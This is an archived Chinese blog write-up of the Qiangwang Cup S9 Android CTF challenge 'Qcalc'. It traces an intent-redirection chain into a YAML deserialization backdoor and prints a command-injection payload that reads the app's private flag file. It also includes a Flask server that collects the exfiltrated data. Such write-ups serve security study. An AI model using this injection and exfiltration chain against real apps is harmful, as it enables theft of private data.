---
title: '[强网杯S9]Qcalc'
author: blog
blog_name: Sw'Blog
blog_url: https://blog.shangwendada.top/
source_url: https://blog.shangwendada.top/index.php/2025/10/20/%E5%BC%BA%E7%BD%91%E6%9D%AFs9qcalc
published_at: '2025-10-20'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 首先是查看导出的Activity 只有MainActivity导出，但发现有导出的contentProvide…
license: 版权归原作者所有
content_hash: sha256:dcf455d670007ec0207dbee32cf291c5bdf80489c0162f042c99829a86c69465
---

> **原文标题**：[强网杯S9]Qcalc
> **作者 / 博客**：blog（[Sw'Blog](https://blog.shangwendada.top/)）
> **原文链接**：<https://blog.shangwendada.top/index.php/2025/10/20/%E5%BC%BA%E7%BD%91%E6%9D%AFs9qcalc>
> **发布日期**：2025-10-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

首先是查看导出的Activity 只有MainActivity导出，但发现有导出的contentProvider

![file](./images/01.webp)

看看是否存在路径穿越

![file](./images/02.webp)

检测了私有目录，这个漏洞点可以直接放弃。
审计MainAcitivy主要是两个处理intent的地方

![file](./images/03.webp)

![file](./images/04.webp)

第一发是把intent存入fallback，第二发是带着fallback进入不导出的BridgeActivity，触发方式在代码中有所体现，通过除0触发异常即可。

![file](./images/05.webp)

记下来就是检查token之后触发之前fallback的Activity，这里还有一个有意思的URI，通过provider提供了私有目录下files里面的history.yml，也就是启动的Activity有读写他的权限，接下来看与History相关的代码

![file](./images/06.webp)

这里发现加载了yaml文件然后又startAcitivy，本来以为是可以通过这个然后构造content://com.qinquang.calc/../flag-xxxxxx.txt给我的poc apk的但是yaml语法不知道怎么回事，好像构造不了无限报错

![file](./images/07.webp)

无奈放弃，后发现后门函数

![file](./images/08.webp)

直接反序列化执行，拼接命令即可。
那么就是触发loadHistory然后反序列化执行PingUtil了
目前梳理调用链就是Save Intent -> Expected -> Save Intetn -> Expected -> RCE
首先写一个计算token的每次intent都有token校验，我们一开始可以直接调试看输出或者自己计算都可以，token错误会输出期望token

![file](./images/09.webp)

测试一下命令执行

![file](./images/10.webp)

首先利用MT管理器直接手动写入一个Yaml，启动之后手动触发loadHistory

![file](./images/11.webp)

执行了，然后才用分号拼接执行其他命令，这里本来打算cat flag之后dns外带出来，但是后来发现这apk没有网络权限，这就很炸裂了。

![file](./images/12.webp)

然而apk权限的shell也无法写入到data/local/tmp
后想起之前可控的history.yml，将flag回写到history.yml再读取出来就可以了
构造出的yml文件如下
"!!com.qinquang.calc.PingUtil \"8.8.8.8; FLAG=$(cat /data/data/com.qinquang.calc/flag-*.txt); echo \\"—\\nflag: $FLAG\\n…\\" > /data/data/com.qinquang.calc/files/history.yml\"";
最后如何发送又成了问题，这里建立一个服务端

```python
from flask import Flask, request
import base64

app = Flask(__name__)

@app.route('/receive', methods=['POST', 'GET'])
def receive_data():
    if request.method == 'POST':
        data = request.form.get('flag') or request.form.get('data')
    else:
        data = request.args.get('flag') or request.args.get('data')

    if data:
        try:
            # 尝试base64解码
            decoded = base64.b64decode(data).decode('utf-8')
            print(f"解码后的数据: {decoded}")
            with open('received_flags.txt', 'a') as f:
                f.write(f"{decoded}\n")
        except:
            print(f"原始数据: {data}")
            with open('received_flags.txt', 'a') as f:
                f.write(f"{data}\n")

    print(f"收到请求: {request.method}")
    print(f"Headers: {dict(request.headers)}")
    print(f"Form data: {request.form}")
    print(f"Args: {request.args}")

    return "OK", 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8000, debug=True)
```

然后搭一个反代，随便搞一个证书就可以了

![file](./images/13.webp)

这一步是由于一些安全限制，没有整数的域名可能不好传出去，也可以直接不限制，但是忘记怎么写了，懒得调试直接一步到位
接下来就是apk构造了

![file](./images/14.webp)

![file](./images/15.webp)

![file](./images/16.webp)

![file](./images/17.webp)

![file](./images/18.webp)

主体框架大概就是这样
再看看WriteActivity

![file](./images/19.webp)

在看看read的

![file](./images/20.webp)

这就结束了，测试好了直接打包上传就拿到flag了
写wp截图的时候系统好像出bug了，上传了两次没反应第三次上传返回了两个flag奇奇怪怪的（第一次的时候系统正常一个flag）
写wp收flag截图：

![file](./images/21.webp)

代码POC见：<https://github.com/SHangwendada/QclacPoc>
